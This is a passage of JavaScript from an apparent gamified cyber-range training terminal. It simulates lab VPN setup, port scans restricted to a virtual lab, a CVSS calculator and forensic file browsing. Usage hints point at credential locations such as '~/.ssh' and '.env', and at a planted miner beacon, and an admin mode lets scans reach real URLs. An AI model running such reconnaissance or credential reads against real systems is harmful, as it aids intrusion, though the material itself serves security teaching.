          printLine('NEXT: Run "vpn-connect ovpn" (or open V-Display -> VPN / WG App) to bring tunnel UP!', 'ok');
        } else {
          printLine('=== [GENERATED CYBER-RANGE WIREGUARD PROFILE :: /etc/wireguard/wg0.conf] ===', 'ok');
          printLine('[Interface]', 'access');
          printLine('PrivateKey = <LOCAL_GENERATED_CURVE25519_KEY>', 'sys');
          printLine('Address = 10.10.24.14/32', 'ok');
          printLine('DNS = 10.10.24.1', 'sys');
          printLine('', 'dim');
          printLine('[Peer]', 'access');
          printLine('PublicKey = FS_LAB_GW_PUBKEY_2027_VERIFIED==', 'sys');
          printLine('Endpoint = lab-gw.fs.local:51820', 'ok');
          printLine('AllowedIPs = 10.10.0.0/16', 'ok');
          printLine('PersistentKeepalive = 25', 'sys');
          printLine('# Bring up on Linux: chmod 600 /etc/wireguard/wg0.conf && sudo wg-quick up wg0', 'dim');
          printLine('NEXT: Run "vpn-connect wg0" (or open V-Display -> VPN / WG App) to connect to all 12 Lab VMs!', 'ok');
        }
        tryAutoVerifyLiveAction(cleaned);
        return true;
      }
      if (cmd === 'vpn-connect' || cmd === 'wg-quick') {
        const isOpen = String(restArgs || '').toLowerCase().includes('ovpn') || String(restArgs || '').toLowerCase().includes('open');
        connectLabVpn(isOpen ? 'OpenVPN' : 'WireGuard', 'terminal');
        playHudSfx('tty-auth-ok');
        printLine(`[${labVpnState.iface.toUpperCase()}] Initializing ${labVpnState.protocol} Curve25519/AES-256-GCM handshake -> lab-gw.fs.local:${isOpen ? '1194' : '51820'}...`, 'sys');
        printLine(`[✓ LAB VPN CONNECTED] Interface: ${labVpnState.iface} • Assigned Lab IP: ${labVpnState.assignedIp}/24 • Subnet: ${labVpnState.subnet} • DNS: ${labVpnState.gateway}`, 'ok');
        printLine('[🧪 12 VIRTUAL CYBER-RANGE LAB VMs UNLOCKED] Run "boxes", "scan lab-vpn-02", or open V-Display -> CyberRange Lab v1.0!', 'access');
        if (typeof syncCtfLeaderboardProfile === 'function' && isTerminalUserVerifiedForWof()) syncCtfLeaderboardProfile();
        tryAutoVerifyLiveAction(cleaned);
        return true;
      }
      if (cmd === 'vpn-disconnect' || cmd === 'vpn-down') {
        disconnectLabVpn();
        playHudSfx('tty-exec');
        printLine('[VPN DISCONNECTED] Lab tunnel wg0/tun0 brought down cleanly. Reconnect anytime via "vpn-connect wg0" or V-Display VPN/WG.', 'warn');
        return true;
      }
      if (cmd === 'vpn-status' || cmd === 'vpn') {
        playHudSfx('tty-exec');
        if (labVpnState.connected) {
          printLine(`=== [LAB VPN INTERFACE // ${labVpnState.iface.toUpperCase()} — CONNECTED] ===`, 'ok');
          printLine(`PROTOCOL   : ${labVpnState.protocol} (Split-Tunnel • Zero DNS Leaks)`, 'sys');
          printLine(`LAB IP     : ${labVpnState.assignedIp}/24  •  Gateway/DNS: ${labVpnState.gateway}`, 'ok');
          printLine(`ROUTED NET : ${labVpnState.subnet} (All 12 Cyber-Range Virtual Machines Reachable!)`, 'access');
          printLine(`ACTIVATED  : ${labVpnState.connectedAt || 'Active'} via ${labVpnState.source.toUpperCase()}`, 'dim');
          tryAutoVerifyLiveAction(cleaned);
        } else {
          printLine('[LAB VPN // DISCONNECTED] Private Cyber-Range subnet 10.10.0.0/16 is currently unreachable.', 'warn');
          printLine('SETUP GUIDE: Run "vpn-guide", generate config via "vpn-gen", and connect via "vpn-connect wg0" (or inside V-Display -> VPN / WG App)!', 'access');
        }
        return true;
      }
      if (cmd === 'boxes' || cmd === 'machines' || cmd === 'labs' || cmd === 'range') {
        playHudSfx('tty-exec');
        reportTerminalProbe(cleaned, 'CTF_SANDBOX_RECON');
        printLine('====================================================================', 'dim');
        printLine(`FS-OS CYBER RANGE // 12 VIRTUAL LAB MACHINES (LAB VPN: ${labVpnState.connected ? `CONNECTED ${labVpnState.iface} ${labVpnState.assignedIp}` : 'DISCONNECTED — run "vpn-guide" / "vpn-connect wg0"'})`, labVpnState.connected ? 'ok' : 'warn');
        CTF_RANGE_BOXES.forEach((b, i) => {
          const vpnOk = !b.requiresVpn || labVpnState.connected;
          const rankOk = ctfQuestState.rank >= b.reqRank || terminalUnlocked;
          const badge = !vpnOk ? '🔐 VPN REQ' : (rankOk ? '● ONLINE  ' : `🔒 R${b.reqRank}+    `);
          printLine(`  [${badge}] #${String(i + 1).padStart(2, '0')} ${b.id.padEnd(14)} (${b.ip.padEnd(12)}) • ${b.tier.padEnd(6)} • ${b.quests} — ${b.os}`, vpnOk && rankOk ? 'ok' : 'dim');
        });
        printLine('EXPLORE: "vpn-guide" -> "vpn-connect wg0" -> "nmap 10.10.24.10" / "scan lab-vpn-02" / "dirb 10.10.14.11"', 'access');
        printLine('====================================================================', 'dim');
        tryAutoVerifyLiveAction(cleaned);
        return true;
      }
      if (cmd === 'scan' || cmd === 'enum' || cmd === 'recon-box' || cmd === 'nmap') {
        const cleanArgs = String(restArgs || '').trim().replace(/(?:^|\s)-[a-zA-Z0-9]+(?:\s+\d[\d,-]*)?/g, ' ').trim();
        const targetRaw = cleanArgs.toLowerCase().replace(/^https?:\/\//, '').replace(/\/.*$/, '').replace(/\.fs\.local$/, '');
        // In Admin Cyberdeck mode (outside Arena), allow real URL scanning (`scan https://...`) to fall through!
        if (cmd === 'scan' && terminalUnlocked && !adminArenaMode && targetRaw && !targetRaw.startsWith('lab-') && !/^10\.10\./.test(targetRaw) && targetRaw !== '127.0.0.1' && targetRaw !== 'localhost') {
          return false;
        }
        if (!targetRaw) {
          printLine('[USAGE] nmap <10.10.14.11 | lab-vault-01 | ... | 127.0.0.1>  (run "boxes" to list all 12 authorized lab targets)', 'warn');
          return true;
        }
        if (targetRaw === '127.0.0.1' || targetRaw === 'localhost' || targetRaw === 'workstation-01') {
          playHudSfx('tty-exec');
          printLine('Starting FS-Nmap 7.95 Authorized Lab Scan against workstation-01 (127.0.0.1)...', 'sys');
          vlabState.sockets.filter((s) => s.state === 'LISTEN' || s.proto === 'udp').forEach((s) => {
            printLine(`  OPEN  ${s.local.padEnd(18)} ${s.proto.toUpperCase().padEnd(4)} ${s.proc.padEnd(14)} — ${s.note}`, 'ok');
          });
          return true;
        }
        const box = CTF_RANGE_BOXES.find((b) => b.id === targetRaw || b.ip === targetRaw || b.host === targetRaw || (targetRaw === 'lab-api-02' && b.id === 'lab-api-03') || (targetRaw === 'lab-cloud-03' && b.id === 'lab-cloud-05') || (targetRaw === 'lab-k8s-04' && b.id === 'lab-k8s-07') || (targetRaw === 'lab-soc-05' && b.id === 'lab-soc-10'));
        if (!box) {
          playHudSfx('tty-deny');
          printLine(`[AUTHORIZED LAB SCOPE] Target "${targetRaw}" is outside the 10.10.0.0/16 FS-OS Cyber-Range. Available VMs: ${CTF_RANGE_BOXES.map((b) => `${b.id} (${b.ip})`).join(', ')}`, 'warn');
          return true;
        }
        if (box.requiresVpn && !labVpnState.connected) {
          playHudSfx('tty-deny');
          printLine(`[🔐 LAB VPN REQUIRED // ${box.id} (${box.ip})] Route to ${box.ip} is unreachable without your Cyber-Range VPN tunnel!`, 'warn');
          printLine('[HOW TO CONNECT] Learn setup via "vpn-guide" -> "vpn-gen" -> "vpn-connect wg0" (OR connect inside V-Display -> VPN / WG App)!', 'access');
          return true;
        }
        if (ctfQuestState.rank < box.reqRank && !terminalUnlocked) {
          playHudSfx('tty-deny');
          printLine(`[BOX SEALED // ${box.id}] Requires Rank ${box.reqRank}+ (Current: Rank ${ctfQuestState.rank}). Clear earlier tier tasks first!`, 'warn');
          return true;
        }
        playHudSfx('tty-exec');
        reportTerminalProbe(cleaned, 'CTF_SANDBOX_RECON');
        printLine(`=== [FS-NMAP PORT & SERVICE ENUMERATION // ${box.host} (${box.ip}) via ${labVpnState.connected ? labVpnState.iface : 'direct-starter'}] ===`, 'ok');
        printLine(`OS FINGERPRINT : ${box.os} • Quest Track: ${box.quests}`, 'sys');
        box.ports.forEach((p) => printLine(`  OPEN  ${p}`, 'ok'));
        box.notes.forEach((n) => printLine(`  FINDING -> ${n}`, 'access'));
        if (vlabState.isolatedHosts.has(box.id)) {
          printLine('  STATUS  -> [✓ EDR NETWORK ISOLATED — Lateral & C2 Egress Severed]', 'ok');
        }
        printLine('NEXT: Try "dirb ' + box.ip + '", "curl -i http://' + box.ip + '/", or "tls-cert ' + box.host + '"!', 'dim');
        printLine('====================================================================', 'dim');
        tryAutoVerifyLiveAction(cleaned);
        return true;
      }
      if (cmd === 'bounties' || cmd === 'bounty' || cmd === 'triage') {
        playHudSfx('tty-exec');
        const solvedSet = new Set(ctfQuestState.solvedQuests);
        const list = CTF_QUEST_CHAIN.filter((q) => q.num >= 136 && q.num <= 185);
        const perPage = 10;
        const totalP = Math.max(1, Math.ceil(list.length / perPage));
        const pNum = Math.min(totalP, Math.max(1, Number(String(restArgs || '').trim()) || 1));
        const slice = list.slice((pNum - 1) * perPage, pNum * perPage);
        printLine('====================================================================', 'dim');
        printLine(`FS-OS BUG-BOUNTY TRIAGE PROGRAM // ${list.length} ORIGINAL CASES (CTF-136..185) — Page ${pNum}/${totalP}`, 'ok');
        slice.forEach((q) => {
          const done = solvedSet.has(q.id);
          const open = isQuestUnlocked(q);
          const tag = done ? '[✓ SOLVED ]' : (open ? '[○ OPEN   ]' : `[🔒 R${q.reqRank}    ]`);
          printLine(`  ${tag} #${q.num} [${q.tierLabel.padEnd(6)}] ${q.title} (+${q.xp} XP)`, done ? 'ok' : (open ? 'sys' : 'dim'));
        });
        printLine(`TIP: "bounties <1-${totalP}>" | "hop 136" to start Bug Bounty Triage | "cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"`, 'dim');
        printLine('====================================================================', 'dim');
        return true;
      }
      if (cmd === 'cvss') {
        const vec = String(restArgs || '').trim().toUpperCase().replace(/^CVSS:3\.[01]\//, '');
        if (!vec || !vec.includes('AV:')) {
          printLine('[USAGE] cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H  (Calculates exact CVSS v3.1 Base Score)', 'warn');
          return true;
        }
        const kv = {};
        vec.split('/').forEach((seg) => {
          const [k, v] = seg.split(':');
          if (k && v) kv[k] = v;
        });
        const AV = { N: 0.85, A: 0.62, L: 0.55, P: 0.2 }[kv.AV];
        const AC = { L: 0.77, H: 0.44 }[kv.AC];
        const scChanged = kv.S === 'C';
        const PR = (scChanged ? { N: 0.85, L: 0.68, H: 0.5 } : { N: 0.85, L: 0.62, H: 0.27 })[kv.PR];
        const UI = { N: 0.85, R: 0.62 }[kv.UI];
        const C = { H: 0.56, L: 0.22, N: 0 }[kv.C];
        const I = { H: 0.56, L: 0.22, N: 0 }[kv.I];
        const A = { H: 0.56, L: 0.22, N: 0 }[kv.A];
        if ([AV, AC, PR, UI, C, I, A].some((x) => x === undefined) || (kv.S !== 'U' && kv.S !== 'C')) {
          printLine('[CVSS v3.1] Missing or invalid metric. Required: AV, AC, PR, UI, S (U/C), C, I, A.', 'warn');
          return true;
        }
        const iss = 1 - ((1 - C) * (1 - I) * (1 - A));
        const impact = scChanged
          ? 7.52 * (iss - 0.029) - 3.25 * Math.pow(iss - 0.02, 15)
          : 6.42 * iss;
        const exploitability = 8.22 * AV * AC * PR * UI;
        let base = 0;
        if (impact > 0) {
          const rawScore = scChanged ? Math.min(1.08 * (impact + exploitability), 10) : Math.min(impact + exploitability, 10);
          base = Math.ceil(rawScore * 10 - 1e-9) / 10;
        }
        const sev = base >= 9.0 ? 'CRITICAL' : (base >= 7.0 ? 'HIGH' : (base >= 4.0 ? 'MEDIUM' : (base > 0 ? 'LOW' : 'NONE')));
        playHudSfx('tty-exec');
        printLine(`[CVSS v3.1] Vector: CVSS:3.1/${vec}`, 'sys');
        printLine(`[CVSS v3.1] Base Score: ${base.toFixed(1)} (${sev})  •  Impact: ${impact.toFixed(2)}  •  Exploitability: ${exploitability.toFixed(2)}`, base >= 9 ? 'crit' : (base >= 7 ? 'warn' : 'ok'));
        return true;
      }
      if (cmd === 'world-preview' || cmd === 'world-teaser' || cmd === 'teaser') {
        playHudSfx('tty-exec');
        const fullOk = isFullWorldAuthorized();
        printLine('====================================================================', 'dim');
        printLine('🌍 WHAT AWAITS INSIDE "WORLD" — REAL-TIME GLOBAL CYBER INTELLIGENCE GLOBE', 'ok');
        printLine('  1. LIVE CYBER WARFARE & ATTACKS  : Real-time SANS ISC DShield, Abuse.ch Feodo C2,', 'sys');
        printLine('                                     CIRCL RansomLook groups & DeFiLlama hacks (0% fake!).', 'sys');
        printLine('  2. LIVE ATTACKED WEBSITES & SITES: Real active ransomware disclosures, live target', 'sys');
        printLine('                                     checker, passive IP/ASN/RDAP/Shodan OSINT drawer.', 'sys');
        printLine('  3. CYBER ARCHIVE & DOCS          : Real historical breach lessons + plain-English', 'sys');
        printLine('                                     "What Happened & How To Defend" security briefings.', 'sys');
        printLine('  4. REAL EARTH, ORBITAL & CAMERAS : Live ISS/CelesTrak satellites, USGS earthquakes,', 'sys');
        printLine('                                     NASA EONET hazards & public global traffic webcams.', 'sys');
        printLine(
          fullOk
            ? '★ STATUS: FULL UNRESTRICTED WORLD ACCESS UNLOCKED! Type "world" or click WORLD tab now! ★'
            : `🔒 UNLOCK PATH: Reach Rank 3 for WORLD Preview — Conquer ALL ${CTF_QUEST_CHAIN.length}/${CTF_QUEST_CHAIN.length} Quests (Rank 9) for FULL UNRESTRICTED WORLD!`,
          fullOk ? 'ok' : 'access'
        );
        printLine('====================================================================', 'dim');
        return true;
      }
      if (cmd === 'profile' || cmd === 'dossier' || cmd === 'myprofile' || cmd === 'finished' || cmd === 'solved') {
        playHudSfx('tty-exec');
        const tc = getTierSolvedCounts();
        const tt = CTF_TIER_TOTALS;
        const pct = Math.round((ctfQuestState.solvedQuests.length / Math.max(1, CTF_QUEST_CHAIN.length)) * 100);
        const curDef = CTF_RANK_DEFS[ctfQuestState.rank] || CTF_RANK_DEFS[0];
        printLine(`=== [CHALLENGER PROFILE // ${ctfQuestState.callsign}] ===`, 'ok');
        printLine(`CAREER RANK : ${curDef.title}`, 'access');
        printLine(`PROGRESS    : ${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} Finished (${pct}%) • ${ctfQuestState.xp.toLocaleString()}/${CTF_TOTAL_XP_POOL.toLocaleString()} XP`, 'sys');
        printLine(`TIER MATRIX : EASY ${tc.easy}/${tt.easy} | NORMAL ${tc.normal}/${tt.normal} | HARD ${tc.hard}/${tt.hard} | ELITE ${tc.elite}/${tt.elite}`, 'sys');
        printLine(`CYBER RANGE : ${CTF_RANGE_BOXES.filter((b) => ctfQuestState.rank >= b.reqRank).length}/5 Virtual Lab Machines Unlocked ("boxes")`, 'ok');
        printLine(`WORLD ACCESS: ${isFullWorldAuthorized() ? '★ FULL UNRESTRICTED WORLD UNLOCKED ★' : (ctfQuestState.rank >= 3 ? 'VISITOR PREVIEW (Complete 150/150 for FULL WORLD)' : 'SEALED (Run "world-preview" to see what awaits!)')}`, isFullWorldAuthorized() ? 'ok' : 'warn');
        if (typeof openCtfProfileModal === 'function') openCtfProfileModal();
        return true;
      }
      if (cmd === 'leaderboard' || cmd === 'ranks' || cmd === 'challengers') {
        playHudSfx('tty-exec');
        printLine('[🏆 GLOBAL RANKS] Opening live Challengers Ranks & Profiles Dashboard...', 'ok');
        if (typeof openCtfLeaderboardModal === 'function') openCtfLeaderboardModal();
        return true;
      }
      if (cmd === 'rank' || cmd === 'score' || cmd === 'progress') {
        playHudSfx('tty-exec');
        const tc = getTierSolvedCounts();
        const tt = CTF_TIER_TOTALS;
        const curDef = CTF_RANK_DEFS[ctfQuestState.rank] || CTF_RANK_DEFS[0];
        const nextDef = CTF_RANK_DEFS[ctfQuestState.rank + 1] || null;
        printLine(`CLEARANCE : ${curDef.title}`, 'ok');
        printLine(`SCORE XP  : ${ctfQuestState.xp.toLocaleString()} / ${CTF_TOTAL_XP_POOL.toLocaleString()} XP  •  Solved: ${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length}`, 'sys');
        printLine(`TIERS     : EASY ${tc.easy}/${tt.easy} • NORMAL ${tc.normal}/${tt.normal} • HARD ${tc.hard}/${tt.hard} • ELITE ${tc.elite}/${tt.elite}`, 'sys');
        printLine(`UNLOCKED  : ${curDef.unlock}`, 'ok');
        if (nextDef) {
          const needQ = Math.max(0, nextDef.minSolved - ctfQuestState.solvedQuests.length);
          const needXp = Math.max(0, nextDef.minXp - ctfQuestState.xp);
          printLine(`NEXT RANK : ${nextDef.title} — needs ${needQ} more solves & ${needXp} more XP -> Unlocks: ${nextDef.unlock}`, 'warn');
        } else {
          printLine(`★ CISO GRANDMASTER ACHIEVED — All ${CTF_QUEST_CHAIN.length} Big Arena Challenges Conquered! FULL WORLD UNLOCKED — type "world"! ★`, 'ok');
        }
        return true;
      }
      if (cmd === 'tools' || cmd === 'toolkit') {
        playHudSfx('tty-exec');
        printLine('FS-OS 9-CATEGORY INTERACTIVE CYBER-RANGE & OFFLINE CODEC LAB (95+ CLI TOOLS):', 'ok');
        printLine('  [WEB]         nmap | dirb <ip> | curl [-i] <url> | patch <svc> <fix> | bounties | cvss', 'access');
        printLine('  [FORENSICS]   ls [-la] | cd | pwd | find | cat | grep | strings | ps aux | ss -tulnp | pcap | mail-inspect | systemctl', 'access');
        printLine('  [LIVE OPS]    chmod <mode> <file> | kill -9 <pid> | rm <file> | ufw deny from <ip> | isolate <vm>', 'ok');
        printLine('  [OSINT]       dig <domain> | tls-cert <host> | whois-lab <ip> | git-log', 'sys');
        printLine('  [REVERSING]   objdump <bin> | decompile <bin> | strings <file> | xxd <file>', 'sys');
        printLine('  [PWN DEFENSE] checksec <bin> | gdb-lab <bin> | patch compiler hardened-elf', 'sys');
        printLine('  [STEGO]       exiftool <file> | binwalk <file> | stego <lsb|zwc> <file>', 'sys');
        printLine('  [MOBILE / HW] apk-inspect <apk> | plist-inspect <plist> | firmware-inspect <fw>', 'sys');
        printLine('  [CRYPTO LAB]  codec | autodecode | b64dec/b32dec/b58dec/b85dec | hex2txt | bin2txt | dec2txt', 'ok');
        printLine('                rot13/rot18/rot47 | caesar-brute | atbash | rev | vigenere-dec | xor | xor-brute', 'sys');
        printLine('                rc4 | aes-enc/aes-dec | cisco7 | jwtdec | hash | hmac | hashid | dbparse | cidr', 'sys');
        printLine(`  [ARENA OPS]   path | notes [add <txt>] | quests [cat|tier|live] | hop <1-${CTF_QUEST_CHAIN.length}|next> | twist | boxes | vpn-guide`, 'warn');
        return true;
      }
      if (cmd === 'path' || cmd === 'learn' || cmd === 'roadmap') {
        playHudSfx('tty-exec');
        const sb = global.FS_VLAB_SANDBOX || {};
        printLine('====================================================================', 'dim');
        printLine('🧭 FS-OS CYBER-RANGE // RECOMMENDED BEGINNER PATH & 9 OFFICIAL CATEGORIES', 'ok');
        printLine('  OFFICIAL CATEGORIES (100% Original Challenges & Flags — Zero Plagiarism):', 'access');
        (sb.categories || []).forEach((c) => {
          const cnt = CTF_QUEST_CHAIN.filter((q) => q.category === c.id).length;
          const done = CTF_QUEST_CHAIN.filter((q) => q.category === c.id && ctfQuestState.solvedQuests.includes(q.id)).length;
          printLine(`  • ${c.label.padEnd(20)} [${String(done).padStart(2)}/${String(cnt).padEnd(2)}] — ${c.desc}`, 'sys');
        });
        printLine('  RECOMMENDED BEGINNER PATH:', 'ok');
        (sb.beginnerPath || []).forEach((step) => printLine(`  ${step}`, 'sys'));
        printLine('  DIFFICULTY FEEL SCALE: Warmup -> Field Ready -> Tactical -> Challenging -> Hardcore -> Apex Boss', 'dim');
        printLine('  START NOW: "quests easy" | "quests web" | "quests forensics" | "quests osint" | "quests live" | "notes"', 'access');
        printLine('====================================================================', 'dim');
        tryAutoVerifyLiveAction(cleaned);
        return true;
      }
      if (cmd === 'notes' || cmd === 'note' || cmd === 'notebook') {
        playHudSfx('tty-exec');
        const sub = restArgs.trim();
        if (/^add\s+/i.test(sub)) {
          const entry = `[${new Date().toISOString().slice(11, 19)}] ${sub.replace(/^add\s+/i, '').trim()}`;
          vlabState.notes.push(entry);
          if (vlabState.notes.length > 60) vlabState.notes.shift();
          try { if (global.localStorage) global.localStorage.setItem(VLAB_NOTES_KEY, JSON.stringify(vlabState.notes)); } catch (_e) { /* ignore */ }
          printLine(`[📝 NOTE SAVED #${vlabState.notes.length}] ${entry}`, 'ok');
          tryAutoVerifyLiveAction(cleaned);
          return true;
        }
        if (sub.toLowerCase() === 'clear') {
          vlabState.notes = [];
          try { if (global.localStorage) global.localStorage.removeItem(VLAB_NOTES_KEY); } catch (_e) { /* ignore */ }
          printLine('[📝 NOTEBOOK CLEARED] Fresh investigation log ready.', 'warn');
          return true;
        }
        printLine(`=== [OPERATOR INVESTIGATION NOTEBOOK // ${vlabState.notes.length} Entries] ===`, 'ok');
        if (!vlabState.notes.length) {
          printLine('  (No notes yet. Record observations via: notes add <your finding>)', 'dim');
        } else {
          vlabState.notes.forEach((n, idx) => printLine(`  ${String(idx + 1).padStart(2, '0')}. ${n}`, 'sys'));
        }
        printLine('USAGE: "notes add <observation>" | "notes clear"', 'dim');
        return true;
      }
      if (cmd === 'reset-lab') {
        vlabState = createFreshVlabState();
        playHudSfx('tty-exec');
        printLine('[✓ VIRTUAL LAB RESET] Workstation filesystem, processes, firewall & configs restored to initial incident state.', 'ok');
        return true;
      }
      if (cmd === 'pwd' && (!terminalUnlocked || adminArenaMode)) {
        playHudSfx('tty-exec');
        printLine(vlabState.cwd, 'ok');
        return true;
      }
      if (cmd === 'cd' && (!terminalUnlocked || adminArenaMode)) {
        const dest = restArgs.trim() || '/home/analyst';
        const norm = normalizeVlabPath(dest);
        if (!isVlabDir(norm)) {
          playHudSfx('tty-deny');
          printLine(`[CD] Directory not found: ${norm}  (Try: /home/analyst, /var/log, /etc, /opt/app, /tmp, /lab/evidence)`, 'warn');
          return true;
        }
        vlabState.cwd = norm;
        playHudSfx('tty-exec');
        printLine(`[CWD] ${vlabState.cwd}`, 'ok');
        return true;
      }
      if ((cmd === 'ls' || cmd === 'dir' || cmd === 'll') && (!terminalUnlocked || adminArenaMode)) {
        playHudSfx('tty-exec');
        reportTerminalProbe(cleaned, 'CTF_SANDBOX_RECON');
        const targetDirArg = restArgs.replace(/(?:^|\s)-[a-zA-Z]+/g, ' ').trim();
        if (!targetDirArg && vlabState.cwd === '/home/analyst' && !restArgs.includes('-')) {
          printLine(`=== [WORKSTATION-01 // ${vlabState.cwd} + /lab/evidence] ===`, 'ok');
          const home = listVlabDirectory('/home/analyst');
          home.dirs.forEach((d) => printLine(`  drwxr-xr-x  analyst  ${d}/`, 'access'));
          home.files.forEach((f) => printLine(`  ${formatOctalToSymbolic(f.entry.mode)}  ${f.entry.owner.padEnd(8)} ${f.name.padEnd(22)} (mode ${f.entry.mode})`, f.entry.mode === '0777' || f.name === '.env' && f.entry.mode === '0644' ? 'warn' : 'sys'));
          printLine('--- KEY DIRECTORIES: /var/log  /etc  /opt/app  /tmp  /var/www/uploads  /lab/evidence ---', 'dim');
          const ev = listVlabDirectory('/lab/evidence');
          ev.files.forEach((f) => {
            const lockedTag = (f.name === 'auth_jwt.tok' && ctfQuestState.rank < 2) || (f.name === 'apex_shard.enc' && ctfQuestState.rank < 3) ? ' [ELEVATE RANK]' : '';
            printLine(`  ${formatOctalToSymbolic(f.entry.mode)}  ${f.entry.owner.padEnd(8)} /lab/evidence/${f.name}${lockedTag}`, lockedTag ? 'warn' : 'dim');
          });
          printLine('Tip: Explore anywhere with "ls -la ~/.ssh", "ls /var/log", "ls /etc/cron.d", "find /", or "cat <path>"!', 'dim');
          return true;
        }
        const listing = listVlabDirectory(targetDirArg || vlabState.cwd);
        if (!listing.dirs.length && !listing.files.length) {
          const single = resolveVlabFile(targetDirArg);
          if (single) {
            printLine(`  ${formatOctalToSymbolic(single.entry.mode)}  ${single.entry.owner.padEnd(8)} ${single.path}  (mode ${single.entry.mode})`, 'ok');
            return true;
          }
          printLine(`[LS] Path not found: ${targetDirArg}`, 'warn');
          return true;
        }
        printLine(`=== [LISTING // ${listing.dir}] ===`, 'ok');
        listing.dirs.forEach((d) => printLine(`  drwxr-xr-x  root     ${d}/`, 'access'));
        listing.files.forEach((f) => printLine(`  ${formatOctalToSymbolic(f.entry.mode)}  ${f.entry.owner.padEnd(8)} ${f.name.padEnd(26)} (mode ${f.entry.mode})`, 'sys'));
        return true;
      }
      if (cmd === 'find' && (!terminalUnlocked || adminArenaMode)) {
        playHudSfx('tty-exec');
        const tok = restArgs.trim().split(/\s+/);
        const base = tok[0] && tok[0].startsWith('/') ? normalizeVlabPath(tok[0]) : '/';
        const kw = (tok[0] && !tok[0].startsWith('/') ? tok[0] : (tok[1] || '')).toLowerCase().replace(/^-name$/i, '');
        const matches = Object.keys(vlabState.files).filter((fp) => fp.startsWith(base === '/' ? '/' : `${base}/`) && (!kw || fp.toLowerCase().includes(kw))).sort();
        printLine(`=== [FIND ${base} ${kw ? `matching "${kw}"` : ''} // ${matches.length} Virtual Files] ===`, 'ok');
        matches.slice(0, 40).forEach((fp) => printLine(`  ${fp}  (${vlabState.files[fp].mode})`, 'sys'));
        return true;
      }
      if (cmd === 'cat' || cmd === 'inspect' || cmd === 'type' || cmd === 'strings' || cmd === 'head' || cmd === 'tail' || cmd === 'file' || cmd === 'stat' || cmd === 'xxd') {
        const cleanArg = restArgs.replace(/^(?:-n\s+\d+\s+|\-\d+\s+)/, '').trim();
        if (!cleanArg) {
          if (terminalUnlocked && !adminArenaMode) return false;
          printLine(`[USAGE] ${cmd} <path|filename> — e.g. "cat /var/log/auth.log", "strings /tmp/.xmr_beacon", "ls /opt/app"`, 'warn');
          return true;
        }
        const resolved = resolveVlabFile(cleanArg);
        if (!resolved) {
          if (terminalUnlocked && !adminArenaMode) return false;
          playHudSfx('tty-deny');
          printLine(`[${cmd.toUpperCase()}] Virtual file "${cleanArg}" not found. Try "find /" or "ls /var/log".`, 'warn');
          return true;
        }
        const baseFn = resolved.path.split('/').pop().toLowerCase();
        if ((baseFn === 'auth_jwt.tok' && ctfQuestState.rank < 2) || (baseFn === 'apex_shard.enc' && ctfQuestState.rank < 3)) {
          playHudSfx('tty-deny');
          printLine(`[SEALED ARTIFACT] "${baseFn}" requires higher CTF Rank (Current: Rank ${ctfQuestState.rank}). Clear earlier quests ("quests") to unlock!`, 'warn');
          return true;
        }
        playHudSfx('tty-exec');
        reportTerminalProbe(cleaned, 'CTF_ARTIFACT_READ');
        if (cmd === 'stat' || cmd === 'file') {
          printLine(`File: ${resolved.path} | Mode: ${resolved.entry.mode} (${formatOctalToSymbolic(resolved.entry.mode)}) | Owner: ${resolved.entry.owner} | Lines: ${resolved.entry.lines.length}`, 'ok');
          if (resolved.entry.lines[0]) printLine(`Header: ${resolved.entry.lines[0]}`, 'sys');
          return true;
        }
        if (cmd === 'xxd') {
          const sample = resolved.entry.lines.slice(0, 3).join('\n');
          printLine(`--- [XXD HEX PREVIEW // ${resolved.path}] ---`, 'ok');
          printLine(`ASCII : ${sample.slice(0, 140)}`, 'sys');
          printLine(`HEX   : ${FS_CODEC.txt2hex(sample.slice(0, 48))}`, 'dim');
          return true;
        }
        printLine(`--- [${resolved.path} • mode ${resolved.entry.mode}] ---`, 'ok');
        const outLines = cmd === 'head' ? resolved.entry.lines.slice(0, 5) : (cmd === 'tail' ? resolved.entry.lines.slice(-5) : resolved.entry.lines);
        outLines.forEach((l) => printLine(l, 'sys'));
        return true;
      }
      if (cmd === 'grep') {
        const m = restArgs.replace(/^-i\s+/, '').match(/^(\S+)\s+(\S+)$/);
        if (!m) { printLine('[USAGE] grep <keyword> <path|filename|*>  (e.g. "grep Failed /var/log/auth.log")', 'warn'); return true; }
        const pat = m[1].replace(/^["']|["']$/g, '').toLowerCase();
        const target = m[2];
        playHudSfx('tty-exec');
        if (target === '*' || target === '.') {
          let totalHits = 0;
          Object.entries(vlabState.files).forEach(([fp, entry]) => {
            entry.lines.forEach((ln) => {
              if (ln.toLowerCase().includes(pat) && totalHits < 25) {
                printLine(`${fp}: ${ln}`, 'ok');
                totalHits += 1;
              }
            });
          });
          if (!totalHits) printLine(`[GREP] 0 matches for "${pat}" across virtual filesystem.`, 'dim');
          return true;
        }
        const resolved = resolveVlabFile(target);
        if (!resolved) { printLine(`[GREP] Virtual file "${target}" not found. Try "find /".`, 'warn'); return true; }
        const hits = resolved.entry.lines.filter((l) => l.toLowerCase().includes(pat));
        if (!hits.length) printLine(`[GREP] 0 matches for "${pat}" in ${resolved.path}.`, 'dim');
        else hits.forEach((h) => printLine(`${resolved.path}: ${h}`, 'ok'));
        return true;
      }
      if (cmd === 'rm' && (!terminalUnlocked || adminArenaMode)) {
        const targetArg = restArgs.replace(/(?:^|\s)-[rfiv]+/g, ' ').trim();
        if (!targetArg) { printLine('[USAGE] rm <path>  (e.g. "rm /etc/cron.d/sys_health_sync")', 'warn'); return true; }
        const resolved = resolveVlabFile(targetArg);
        if (!resolved) { playHudSfx('tty-deny'); printLine(`[RM] No such file: ${targetArg}`, 'warn'); return true; }
        if (resolved.path.startsWith('/lab/evidence/')) {
          playHudSfx('tty-deny');
          printLine(`[RM] Protected read-only forensic evidence: ${resolved.path}`, 'warn');
          return true;
        }
        delete vlabState.files[resolved.path];
        playHudSfx('tty-auth-ok');
        printLine(`[✓ REMOVED] Eradicated ${resolved.path} from workstation-01 cleanly.`, 'ok');
        tryAutoVerifyLiveAction(cleaned);
        return true;
      }
      if (cmd === 'crontab' && (!terminalUnlocked || adminArenaMode)) {
        playHudSfx('tty-exec');
        const cronEntry = vlabState.files['/etc/cron.d/sys_health_sync'];
        if (restArgs.includes('-r')) {
          if (cronEntry) delete vlabState.files['/etc/cron.d/sys_health_sync'];
